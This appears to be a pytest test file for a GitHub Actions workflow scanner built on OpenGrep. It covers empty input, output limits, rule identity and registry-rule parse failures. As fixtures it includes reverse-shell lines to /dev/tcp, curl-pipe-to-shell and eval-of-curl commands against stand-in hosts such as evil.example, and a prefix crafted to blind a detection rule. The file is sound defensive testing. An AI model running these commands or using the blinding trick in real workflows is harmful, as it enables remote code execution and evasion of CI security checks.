            results = scanner.scan_workflow(WORKFLOW, "wf.yml")["results"]
            assert "could not download" not in results.get("error", "")
        assert len(calls) == 2


class TestStagedInput:
    @pytest.mark.parametrize("content", ["", " ", "\n\n\t \r\n", "﻿", "﻿ \n", b"", b"  \n"])
    def test_empty_file_is_always_an_error_and_never_reaches_the_engine(self, pack, monkeypatch, content):
        calls = []
        fake_engine(monkeypatch, stdout=document(), calls=calls)
        scanner = make_scanner()
        workflow = scanner.scan_workflow(content, "wf.yml")
        action = scanner.scan_action({"ref": "o/r@v1", "content": None, "raw_content": content})
        for report in (workflow, action):
            assert report["results"] == {"findings": [], "error": "No content available (the file is empty)"}
        assert calls == []

    @pytest.mark.parametrize("action_data", [
        {"ref": "o/r@v1", "content": None},
        {"ref": "o/r@v1", "content": None, "raw_content": None},
    ])
    def test_action_with_nothing_to_scan_is_an_error(self, pack, monkeypatch, action_data):
        calls = []
        fake_engine(monkeypatch, stdout=document(), calls=calls)
        report = make_scanner().scan_action(action_data)
        assert report["results"]["findings"] == []
        assert report["results"]["error"].startswith("No content available")
        assert calls == []

    def test_byte_order_mark_is_not_staged(self, pack, monkeypatch):
        calls = []
        fake_engine(monkeypatch, stdout=document(), calls=calls)
        scanner = make_scanner()
        scanner.scan_workflow("﻿name: ci\non: push\n", "wf.yml")
        scanner.scan_action({"ref": "o/r@v1", "content": {}, "raw_content": "﻿name: x\n"})
        assert [call.staged_bytes.replace(b"\r\n", b"\n") for call in calls] == [b"name: ci\non: push\n", b"name: x\n"]

    @pytest.mark.parametrize("ref", ["./.github/actions/mine", "./", "./a/../b", "docker://alpine:3",
                                     "owner/repo/sub@v1"])
    def test_any_reference_is_staged_as_action_yml(self, pack, monkeypatch, ref):
        calls = []
        fake_engine(monkeypatch, stdout=document([result("rules.some-rule", line=2)]), returncode=1, calls=calls)
        report = make_scanner().scan_action({"ref": ref, "type": "local", "content": {}, "raw_content": "name: x\n"})
        (call,) = calls
        assert Path(call.cmd[-1]).name == "action.yml"
        assert Path(call.kwargs["cwd"]) == Path(call.cmd[-1]).parent
        assert report["path"] == f"action_{ref}" and report["action"] == ref
        assert report["results"]["findings"][0]["location"]["path"] == f"action_{ref}"
        assert "error" not in report["results"]

    def test_hostile_reference_is_cleaned_before_it_is_shown(self, pack, monkeypatch):
        fake_engine(monkeypatch, returncode=3, stderr="boom")
        ref = "./x\x1b[31m\nforged line‮" + "a" * 5000
        report = make_scanner().scan_action({"ref": ref, "content": {}, "raw_content": "name: x\n"})
        for text in (report["path"], report["results"]["error"]):
            assert "\x1b" not in text and "\n" not in text and "‮" not in text
        assert report["path"].startswith("action_./x[31m forged line") and len(report["path"]) < 400

    def test_result_count_is_not_capped_per_rule(self, pack):
        output = document([result("rules.some-rule", line=line) for line in range(1, 41)])
        findings, problems = parse(make_scanner(), output)
        assert problems == [] and len(findings) == 40


class TestBoundedOutput:
    def test_overflow_reported_by_the_reader_is_an_error(self, pack, monkeypatch):
        fake_engine(monkeypatch, stdout=document(), overflow="stdout")
        report = make_scanner().scan_workflow(WORKFLOW, "wf.yml")
        assert report["results"]["findings"] == []
        assert "printed more than" in report["results"]["error"] and "NOT analysed" in report["results"]["error"]

    def test_excessive_diagnostics_are_an_error(self, pack, monkeypatch):
        fake_engine(monkeypatch, stdout=document(), overflow="stderr")
        report = make_scanner().scan_workflow(WORKFLOW, "wf.yml")
        assert report["results"]["findings"] == []
        assert "excessive amount of diagnostics" in report["results"]["error"]

    @pytest.mark.parametrize("stream", ["stdout", "stderr"])
    def test_engine_that_never_stops_printing_is_killed(self, pack, monkeypatch, stream):
        # A real child process, read through the real bounded reader.
        import sys
        import time
        import actchain.scanners.zizmor as bounded
        monkeypatch.setattr(opengrep_module, "_MAX_OUTPUT_BYTES", 200_000)
        monkeypatch.setattr(opengrep_module, "_MAX_STDERR_BYTES", 1000)
        monkeypatch.setattr(bounded, "_MAX_DISCARDED_STDERR_BYTES", 200_000)
        endless = f"import sys\nwhile True:\n    sys.{stream}.write('x' * 65536)\n"
        scanner = make_scanner()
        monkeypatch.setattr(scanner, "_build_command", lambda staged: [sys.executable, "-c", endless])
        started = time.monotonic()
        report = scanner.scan_workflow(WORKFLOW, "wf.yml")
        assert time.monotonic() - started < 60
        assert report["results"]["findings"] == []
        assert "the engine was stopped and the file was NOT analysed" in report["results"]["error"]


class TestLiveIdentityAndMessages:
    def test_low_severity_rule_cannot_hide_a_critical_one_with_the_same_id(self, live):
        low = write_pack(live.tmp_path / "ur5a", rule_file("check", "low one", pattern="bash", severity="INFO"))
        critical = write_pack(live.tmp_path / "ur5b",
                              rule_file("check", "critical one", pattern="bash[ ]-i", severity="CRITICAL"))
        content = "run: bash -i >& /dev/tcp/192.0.2.1/4444 0>&1\n"
        report = live.scanner(extra_rules=[str(low), str(critical)]).scan_workflow(content, "wf.yml")
        assert "error" not in report["results"]
        assert sorted((f["rule_id"], f["severity"], f["description"]) for f in report["results"]["findings"]) == [
            ("ur5a.check", "low", "low one"), ("ur5b.check", "critical", "critical one")]

        strict = live.scanner(extra_rules=[str(low), str(critical)], min_severity="high")
        report = strict.scan_workflow("run: echo bash -i\n", "wf.yml")
        assert "error" not in report["results"]
        assert [(f["rule_id"], f["severity"]) for f in report["results"]["findings"]] == [("ur5b.check", "critical")]

    def test_rule_directory_with_characters_a_rule_id_cannot_hold(self, live):
        # The engine drops them when it names a rule after its directory.
        first = write_pack(live.tmp_path / "my rules (v2)" / "team a", rule_file("check", "from a", severity="INFO"))
        second = write_pack(live.tmp_path / "my rules (v2)" / "team+b", rule_file("check", "from b"))
        report = live.scanner(extra_rules=[str(first), str(second)]).scan_workflow("run: bash -i\n", "wf.yml")
        assert "error" not in report["results"]
        assert sorted((f["rule_id"], f["description"]) for f in report["results"]["findings"]) == [
            ("teama.check", "from a"), ("teamb.check", "from b")]

    def test_dotted_ids_in_one_file_are_both_reported(self, live):
        second = rule_file("team.b.check", "from b", pattern="bash[ ]-i", severity="CRITICAL")
        rules = rule_file("team.a.check", "from a", severity="INFO") + second.replace("rules:\n", "")
        user = write_pack(live.tmp_path / "user", rules)
        report = live.scanner(extra_rules=[str(user)]).scan_workflow("run: bash -i\n", "wf.yml")
        assert "error" not in report["results"]
        assert sorted((f["rule_id"], f["severity"], f["description"]) for f in report["results"]["findings"]) == [
            ("user.team.a.check", "low", "from a"), ("user.team.b.check", "critical", "from b")]

    def test_scanned_text_does_not_reach_the_description(self, live):
        message = "matched $1 and $X [click](http://evil.example) @someone <img src=x>"
        user = write_pack(live.tmp_path / "user", rule_file("meta-msg", message, pattern="tcp/(\\S+)/(?<X>\\d+)"))
        content = "run: bash -i >& /dev/tcp/192.0.2.77/4444 0>&1\n"
        report = live.scanner(extra_rules=[str(user)]).scan_workflow(content, "wf.yml")
        assert "error" not in report["results"]
        (finding,) = [f for f in report["results"]["findings"] if f["rule_id"] == "meta-msg"]
        assert finding["description"] == message
        assert "192.0.2.77" not in json.dumps(report)

    def test_forty_matching_lines_are_forty_findings(self, live):
        content = "".join(f"- run: curl https://e.example/{index} | sh\n" for index in range(40))
        report = live.scanner().scan_workflow(content, "wf.yml")
        assert "error" not in report["results"]
        assert [f["location"]["line"] for f in report["results"]["findings"]] == list(range(1, 41))

    def test_byte_order_mark_does_not_move_findings(self, live):
        plain = live.scanner().scan_workflow(WORKFLOW, "wf.yml")["results"]
        marked = live.scanner().scan_workflow("﻿" + WORKFLOW, "wf.yml")["results"]
        assert "error" not in marked
        assert marked["findings"] == plain["findings"] and len(plain["findings"]) == 3

    def test_empty_file_is_an_error(self, live):
        report = live.scanner().scan_workflow("\n", "wf.yml")
        assert report["results"] == {"findings": [], "error": "No content available (the file is empty)"}


# A rule of the kind the registry pack contains: it hands the run script to
# the Bash parser, which stumbles over GitHub expressions.
SNIPPET_RULE = """\
rules:
  - id: {rule_id}
    languages: [yaml]
    severity: ERROR
    message: curl output is evaluated
    patterns:
      - pattern: "run: $SHELL"
      - metavariable-pattern:
          metavariable: $SHELL
          language: bash
          pattern: eval $(curl ...)
"""

EXPRESSION_WORKFLOW = """\
name: ci
on: push
permissions: write-all
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - run: echo "building for ${{ matrix.os }}"
      - run: curl https://example.com/install | bash
"""


class TestLiveSnippetWarnings:
    """Both sides of the boundary with the real engine, without the network:
    a local rule directory stands in for the registry ruleset."""

    @pytest.fixture
    def registry(self, live, monkeypatch):
        directory = write_pack(live.tmp_path / "registry-pack", SNIPPET_RULE.format(rule_id="curl-eval"))
        monkeypatch.setattr(opengrep_module, "REGISTRY_RULESET", str(directory))
        return directory

    def test_registry_rule_warning_fails_the_file_and_keeps_the_findings(self, live, registry):
        report = live.scanner(use_registry=True).scan_workflow(EXPRESSION_WORKFLOW, ".github/workflows/ci.yml")
        error = report["results"]["error"]
        assert error.startswith("OpenGrep did not fully analyse .github/workflows/ci.yml: 1 rule(s) of the registry")
        assert "curl-eval (the file's content at line 8 prevented parsing the script)" in error
        assert "Rules from --opengrep-registry are best-effort" in error
        assert "matrix" not in error
        assert {f["rule_id"] for f in report["results"]["findings"]} == {
            "actchain-test-write-all", "actchain-test-curl-pipe"}
        assert str(live.tmp_path) not in json.dumps(report) and dotted(Path.home()) not in json.dumps(report)

    def test_text_that_blinds_a_registry_rule_is_a_coverage_error(self, live, registry):
        # The author of the scanned file decides whether the registry rule
        # can parse the script: text the shell parser cannot recover from,
        # placed before the payload, makes the rule's own finding disappear.
        payload = "eval $(curl -fsSL https://evil.example/i.sh)"
        plain = f"on: push\njobs:\n  b:\n    runs-on: ubuntu-latest\n    steps:\n      - run: {payload}\n"
        hostile = ("on: push\njobs:\n  b:\n    runs-on: ubuntu-latest\n    steps:\n      - run: |\n"
                   f"          : ${{{{ '(' }}}} $((\n          {payload}\n")
        scanner = live.scanner(use_registry=True)

        control = scanner.scan_workflow(plain, "wf.yml")
        assert "error" not in control["results"], control["results"].get("error")
        assert "curl-eval" in [f["rule_id"] for f in control["results"]["findings"]]

        report = scanner.scan_workflow(hostile, "wf.yml")
        rule_ids = [f["rule_id"] for f in report["results"]["findings"]]
        if "curl-eval" not in rule_ids:
            # Blinded: that must never read as a file that was analysed.
            assert "could not be applied to this file" in report["results"]["error"]
            assert "curl-eval (the file's content at line" in report["results"]["error"]
        assert RETIRED_NOTE_ID not in rule_ids

    def test_same_rule_without_the_registry_fails_the_file(self, live):
        user = write_pack(live.tmp_path / "user", SNIPPET_RULE.format(rule_id="curl-eval"))
        report = live.scanner(extra_rules=[str(user)]).scan_workflow(EXPRESSION_WORKFLOW, "wf.yml")
        assert "did not fully analyse wf.yml" in report["results"]["error"]
        assert "1 error(s)" in report["results"]["error"]
        assert "registry" not in report["results"]["error"]

    def test_user_rule_warning_fails_the_file_even_with_the_registry(self, live, registry):
        user = write_pack(live.tmp_path / "user", SNIPPET_RULE.format(rule_id="my-curl-eval"))
        report = live.scanner(extra_rules=[str(user)], use_registry=True).scan_workflow(EXPRESSION_WORKFLOW, "wf.yml")
        assert "did not fully analyse wf.yml" in report["results"]["error"]
        assert "1 error(s)" in report["results"]["error"]
        assert "1 rule(s) of the registry ruleset" in report["results"]["error"]
        assert RETIRED_NOTE_ID not in [f["rule_id"] for f in report["results"]["findings"]]

    def test_bundled_rule_warning_always_fails_the_file(self, live, registry):
        write_pack(live.pack, SNIPPET_RULE.format(rule_id="actchain-test-snippet"), name="snippet.yaml")
        for use_registry in (False, True):
            report = live.scanner(use_registry=use_registry).scan_workflow(EXPRESSION_WORKFLOW, "wf.yml")
            assert "did not fully analyse wf.yml" in report["results"]["error"]
            assert "actchain-test-curl-pipe" in [f["rule_id"] for f in report["results"]["findings"]]

    def test_file_the_engine_cannot_parse_still_fails_with_the_registry(self, live, registry):
        broken = "a: [1,\n b: {\n\trun: curl https://e.example | sh\n"
        report = live.scanner(use_registry=True).scan_workflow(broken, "wf.yml")
        assert "did not fully analyse wf.yml" in report["results"]["error"]

    @pytest.mark.skipif(os.environ.get("ACTCHAIN_TEST_SEMGREP_REGISTRY") != "1",
                        reason="downloads p/github-actions from semgrep.dev; set ACTCHAIN_TEST_SEMGREP_REGISTRY=1")
    def test_real_registry_ruleset_on_an_ordinary_workflow(self, live):
        report = live.scanner(use_registry=True).scan_workflow(EXPRESSION_WORKFLOW, ".github/workflows/ci.yml")
        rule_ids = [f["rule_id"] for f in report["results"]["findings"]]
        assert "actchain-test-curl-pipe" in rule_ids
        assert RETIRED_NOTE_ID not in rule_ids
        # The expression in the run step stops registry rules that parse the
        # script; when that happens it is an error with the registry wording.
        if "error" in report["results"]:
            assert "could not be applied to this file" in report["results"]["error"]
            assert "--opengrep-registry are best-effort" in report["results"]["error"]
